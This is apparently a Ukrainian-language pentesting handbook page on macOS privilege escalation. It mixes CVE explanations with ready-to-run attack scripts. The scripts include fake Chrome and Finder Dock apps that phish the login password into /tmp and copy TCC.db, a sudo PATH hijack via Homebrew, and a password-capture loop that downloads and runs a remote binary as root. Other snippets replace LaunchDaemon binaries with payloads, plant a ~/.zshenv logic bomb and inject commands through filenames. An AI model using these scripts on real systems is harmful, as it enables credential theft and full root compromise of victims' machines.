# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Підвищення привілеїв у macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Підвищення привілеїв через TCC

Якщо ви шукаєте інформацію про підвищення привілеїв через TCC, перейдіть сюди:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Підвищення привілеїв у Linux

Багато методів підвищення привілеїв, які працюють у Linux чи інших Unix-подібних системах, застосовні й до macOS. Дивіться:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Взаємодія з користувачем

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Перехоплення sudo

Оригінальний [метод перехоплення sudo описано в дописі про підвищення привілеїв у Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Однак macOS **зберігає** **`PATH`** користувача, коли той виконує **`sudo`**. Це означає, що для здійснення цієї атаки можна також **перехопити інші виконувані файли** , які жертва виконає під час **запуску sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Зауважте, що користувачі термінала дуже ймовірно мають **встановлений Homebrew**. Тож можна перехопити виконувані файли в **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Імітація Dock

За допомогою певної **соціальної інженерії** можна **видати, наприклад, свою програму за Google Chrome** у Dock і фактично запустити власний скрипт:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Деякі поради:

- Перевірте, чи є в Dock Chrome, і якщо так, **видаліть** цей елемент і **додайте** **підроблений** **елемент Chrome на те саме місце** в масиві Dock.

<details>
<summary>Скрипт для імітації Chrome у Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Деякі поради:

- **Видалити Finder із Dock неможливо**, тож якщо ви збираєтеся додати його до Dock, можна розмістити підроблений Finder поруч зі справжнім. Для цього потрібно **додати елемент підробленого Finder на початок масиву Dock**.
- Інший варіант — не розміщувати його в Dock, а просто відкрити: «Finder просить дозволу керувати Finder» — це не так уже й дивно.
- Ще один спосіб **підвищити привілеї до root без запиту** пароля й огидного віконця — змусити Finder справді запросити пароль для виконання дії з підвищеними привілеями:
  - Попросіть Finder скопіювати новий файл **`/etc/pam.d`** **`sudo`** (у запиті пароля буде зазначено: «Finder хоче скопіювати sudo»)
  - Попросіть Finder скопіювати новий **плагін авторизації** (можна вказати ім’я файлу так, щоб у запиті пароля було зазначено: «Finder хоче скопіювати Finder.bundle»)

<details>
<summary>Скрипт для імітації Finder у Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Фішинг із запитом пароля + повторне використання sudo

Зловмисне ПЗ часто зловживає взаємодією з користувачем, щоб **отримати пароль облікового запису з правами sudo** і програмно повторно його використовувати. Типова послідовність:

1. Визначити користувача, який увійшов у систему, за допомогою `whoami`.
2. **Повторювати запити пароля в циклі** , доки `dscl . -authonly "$user" "$pw"` не поверне успішний результат.
3. Кешувати облікові дані (наприклад, у `/tmp/.pass`) і виконувати привілейовані дії за допомогою `sudo -S` (передаючи пароль через stdin).

Приклад мінімального ланцюжка:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Потім викрадений пароль можна повторно використати, щоб **зняти карантин Gatekeeper за допомогою `xattr -c`**, скопіювати LaunchDaemons чи інші привілейовані файли та виконати додаткові етапи без взаємодії з користувачем.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Перевірка перехоплених паролів через PAM

Захищений запит пароля, що виглядає як системний, може збирати пароль облікового запису й перевіряти його в тому самому процесі через PAM, не запускаючи `dscl`, `security` або `osascript`. Викликач запускає транзакцію PAM за допомогою `pam_start`, передає введений пароль через callback-обробник взаємодії, викликає `pam_authenticate` і завершує транзакцію за допомогою `pam_end`. Якщо перевірка не пройшла, можна знову показати поле для введення пароля; успішна перевірка підтверджує пароль, не запускаючи окремого процесу перевірки. Сама автентифікація PAM **не** надає викликачеві підвищених привілеїв і не дозволяє виконувати привілейовані операції.<sup>[[9]](#references)[[10]](#references)</sup>

Якщо паролі для входу в систему та Keychain збігаються, перехоплений пароль також може підійти для операцій, що вимагають поточного пароля Keychain; див. [обмеження ACL Keychain і списку розділів](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Новіші вектори, специфічні для macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Застарілий `AuthorizationExecuteWithPrivileges` досі працює

`AuthorizationExecuteWithPrivileges` визнано застарілим у версії 10.7, але **він досі працює в Sonoma/Sequoia**. Багато комерційних програм оновлення викликають `/usr/libexec/security_authtrampoline` із ненадійним шляхом. Якщо цільовий двійковий файл доступний для запису користувачеві, можна підкласти троянську програму й скористатися легітимним запитом пароля:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Поєднайте це з **описаними вище прийомами маскування** , щоб показати правдоподібне діалогове вікно запиту пароля.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Аналіз привілейованих допоміжних програм і XPC

Багато сучасних сторонніх способів підвищення привілеїв у macOS працюють за однаковою схемою: **LaunchDaemon із правами root** надає **службу Mach/XPC** із **`/Library/PrivilegedHelperTools`**, а потім допоміжна програма або **не перевіряє клієнта**, перевіряє його **надто пізно** (гонка PID) або надає **метод із правами root** , який використовує **шлях або скрипт, контрольований користувачем**. Саме до цього класу належать помилки в багатьох нещодавніх допоміжних програмах VPN-клієнтів, ігрових лаунчерів і програм оновлення.<sup>[[2]](#references)</sup>

Короткий контрольний список для первинного аналізу:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Зверніть особливу увагу на допоміжні програми, які:

- продовжують приймати запити **після видалення** , оскільки завдання залишилося завантаженим у `launchd`
- виконують скрипти або читають конфігурацію з **`/Applications/...`** чи інших шляхів, доступних для запису користувачам без прав root
- покладаються на перевірку вузлів за **PID** або лише за **ідентифікатором пакета** , яку можна обійти через змагання за часом

Докладніше про помилки авторизації допоміжних засобів дивіться [на цій сторінці](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Шляхи файлової системи, передані оболонці з правами root

Агент моніторингу файлів із підвищеними привілеями може перетворити звичайне створення файлу на виконання коду, якщо вставить шлях `srcFile` або `trgfile` із події в команду й запустить її за допомогою `NSTask` як `/bin/bash -c`. У версіях агента Proofpoint ITM для macOS 4.4.3.148–5.0.1, про які повідомлялося, служба FAM із правами root робила це, коли OneDrive Known Folder Move (KFM) повідомляв про зміни в керованій папці `~/Documents` або `~/Desktop`. Подвійні лапки навколо шляху **не** захищали його: Bash і далі обробляє `$(...)` і зворотні апострофи всередині подвійних лапок.<sup>[[11]](#references)</sup>

Для авторизованого тестування перевірте, що FAM працює з правами root і отримує події з каталогу, яким керує OneDrive KFM. Контрольоване ім’я файлу має містити синтаксис оболонки буквально, без його виконання в оболонці, що створює файл. Ім’я файлу не може містити `/`, тому підстановку зі шляхом не можна використати як одне ім’я файлу. Перевірте фактичну ідентичність служби, а не робіть висновок на підставі власника файлу-маркера.<sup>[[11]](#references)</sup>

**Неробоча перевірка імені файлу:** наведений нижче приклад не створює потрібний файл. Символ `/` у буквальному записі підстановки трактується як роздільник шляху, а не як частина імені файлу, тому остаточне зчитування не може підтвердити виконання з правами root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Така сама помилка перетворення шляху на команду оболонки траплялася і під час перевірки міток Microsoft Information Protection (MIP) у файлах `.docx`, `.xlsx` і `.pptx`: `OITMIPLabels.initWithFile:` формував команду оболонки для `/usr/bin/file`, а `getXMLFromDoc:` формував команду для `unzip -p` і `docProps/custom.xml`. Це **альтернативний тригер тієї самої ін’єкції**, а не окремий примітив експлуатації; перш ніж тестувати, переконайтеся, що функція обробки міток справді працює з контрольованим файлом.<sup>[[11]](#references)</sup>

Для аналізу бінарного файлу перевірте місця виклику `NSTask setLaunchPath:` в агенті Mach-O для ARM64, відстежте використання рядка `/bin/bash` і простежте аргументи `NSString stringWithFormat:` до шляхів із подій файлової системи або документів. Використовуйте `fs_usage`, щоб зіставити створення файлу, доставлення через FileProvider і обробку службою. У методах, про які повідомлялося, використовувався спільний шаблон запуску оболонки; основи трасування описано в матеріалі [«Перевірка програм macOS»](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Успадкування середовища сценаріями PackageKit (CVE-2024-27822)

До виправлення Apple у **Sonoma 14.5**, **Ventura 13.6.7** і **Monterey 12.7.5**, ініційовані користувачем інсталяції через **`Installer.app`** / **`PackageKit.framework`** могли запускати **сценарії PKG від імені root у середовищі поточного користувача**. Це означає, що пакет із **`#!/bin/zsh`** завантажував би **`~/.zshenv`** зловмисника й запускав його від імені **root** , коли жертва встановила б пакет.<sup>[[3]](#references)</sup>

Це особливо цікаво як **логічна бомба**: достатньо отримати початковий доступ до облікового запису користувача та доступ на запис до файлу запуску оболонки, а потім дочекатися, поки користувач запустить будь-який уразливий інсталятор на основі **zsh** . Зазвичай це **не** стосується розгортань **MDM/Munki** , оскільки вони виконуються в середовищі користувача root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Якщо хочете глибше розібратися зі зловживаннями, специфічними для інсталяторів, дивіться також [цю сторінку](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Колізія місця встановлення інсталятора через `.localized`

Деякі сторонні інсталятори реєструють root LaunchDaemon, виконуваний файл якого вказано за фіксованим шляхом у `/Applications/Target.app`. Якщо зловмисник може першим створити цей пакет застосунку з **іншим ідентифікатором пакета**, Installer може зберегти підставний пакет і розмістити справжній застосунок у `/Applications/Target.localized/Target.app`. Демон і далі вказує на початковий шлях. Тож контрольований зловмисником виконуваний файл усередині підставного пакета згодом може запуститися від імені root.<sup>[[8]](#references)</sup>

Основні передумови:<sup>[[8]](#references)</sup>

1. Зловмисник може створити або контролювати очікуваний шлях до застосунку.
2. Пакет не видаляє конфліктний пакет застосунку.
3. Привілейоване завдання використовує жорстко заданий шлях усередині цього пакета.
4. Користувач або робочий процес MDM встановлює пакет і реєструє завдання.

Шукайте переміщені пакети застосунків, а потім перевірте цілі LaunchDaemon за допомогою циклу переліку в наступному розділі:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Безпечніший інсталятор визначає остаточне розташування пакета застосунку й зберігає привілейовані виконувані файли в місці, що належить root, наприклад у `/Library/PrivilegedHelperTools`. Перед реєстрацією або запуском завдання він також має перевірити власника й підпис коду.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Перехоплення цілі LaunchDaemon із доступом на запис

Plist LaunchDaemon може належати root, хоча його `Program` або перший елемент `ProgramArguments` вказує на каталог, доступний користувачеві для запису. Перевіряйте **весь шлях**, а не лише режим доступу до виконуваного файла. Якщо батьківський каталог доступний для запису, зловмисник може перейменувати виконуваний файл, що належить root, і створити на тому самому шляху підміну. Підміна запуститься від імені root під час наступного запуску завдання. Для цього достатньо перезавантаження або звичайного перезапуску служби. Зловмиснику не потрібен дозвіл, щоб виконати `launchctl bootstrap` у системному домені.<sup>[[7]](#references)</sup>

Спершу перелічіть кожну ціль і її безпосереднього батька:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Якщо файл або його батьківський каталог доступний для запису, збережіть оригінальний бінарний файл і замініть шлях на виконуване корисне навантаження. Потім дочекайтеся перезапуску вже завантаженої служби-демона.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Гонка в XNU SMR із вказівником на облікові дані (CVE-2025-24118)

Вразливий шлях `kauth_cred_proc_update` оновлював `proc_ro.p_ucred` за допомогою неатомарного API `zalloc_ro_mut`, тоді як читачі SMR завантажували вказівник без блокування. У публічному тригері використовується спеціально підготовлений бінарний файл із бітом setgid. Один потік перемикається між реальним і ефективним ідентифікаторами групи, тоді як інший потік постійно викликає системний виклик, наприклад `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Сприймайте це як **примітив для створення гонки**, а не як готовий експлойт для отримання root-прав. Опублікований PoC демонструє пошкодження вказівника на облікові дані. Зазвичай це завершується панікою ядра. Дослідник відтворив пошкодження лише на Intel і не продемонстрував детермінованого контролю над отриманим об’єктом облікових даних. В macOS 15.3 Apple замінила оновлення на атомарний обмін вказівників.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Обхід SIP через Асистент міграції («Migraine», CVE-2023-32369)

Навіть якщо ви вже маєте права root, SIP усе одно блокує запис до системних розташувань. Помилка **Migraine** зловживає правом Migration Assistant `com.apple.rootless.install.heritable`, щоб запустити дочірній процес, який успадковує можливість обходити SIP і перезаписує захищені шляхи (наприклад, `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Ланцюжок:

1. Отримайте права root у запущеній системі.
2. Спровокуйте `systemmigrationd`, передавши спеціально сформований стан, щоб запустити бінарний файл під контролем зловмисника.
3. Скористайтеся успадкованим правом, щоб змінити файли, захищені SIP; зміни збережуться навіть після перезавантаження.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Підміна виразів NSPredicate/XPC (клас помилок CVE-2023-23530/23531)

Кілька демонів Apple приймають об’єкти **NSPredicate** через XPC і перевіряють лише поле `expressionType`, значення якого контролює зловмисник. Створивши предикат, який обчислює довільні селектори, можна досягти **виконання коду в системних службах XPC із правами root** (наприклад, `coreduetd`, `contextstored`). У поєднанні з початковим виходом із пісочниці програми це дає змогу **підвищити привілеї без запитів до користувача**. Шукайте кінцеві точки XPC, які десеріалізують предикати й не мають надійного відвідувача.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC — підвищення привілеїв до рівня root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 — обхід TCC і підвищення привілеїв через mount_apfs

**Будь-який користувач** (навіть без привілеїв) може створити й змонтувати знімок Time Machine за допомогою `-o noowners` і **отримати доступ до ВСІХ файлів** цього знімка, обходячи перевірки власника на активному томі. Єдина необхідна умова — щоб застосунок (наприклад, `Terminal`) мав **повний доступ до диска** (`kTCCServiceSystemPolicyAllfiles`).

Команди та повне пояснення наведено на сторінці про обходи TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Конфіденційна інформація

Це може стати в пригоді для підвищення привілеїв:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Pentest Partners — 2025, рік інфостілерів](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: локальне підвищення привілеїв у AWS Client VPN для macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: підвищення привілеїв у macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Обхід SIP «Migraine» від Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Центр передових досліджень Trellix — новий клас помилок підвищення привілеїв у macOS та iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Перехоплення LaunchDaemon: підвищення привілеїв і закріплення в системі через незахищені дозволи на папки](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [Локальне підвищення привілеїв у macOS через каталог .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs — PamStealer: шкідливе ПЗ для macOS, що маскується під застосунок для керування буфером обміну](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist — MacSync під мікроскопом](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox — впровадження команд із правами root через FAM у Proofpoint ITM для macOS](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
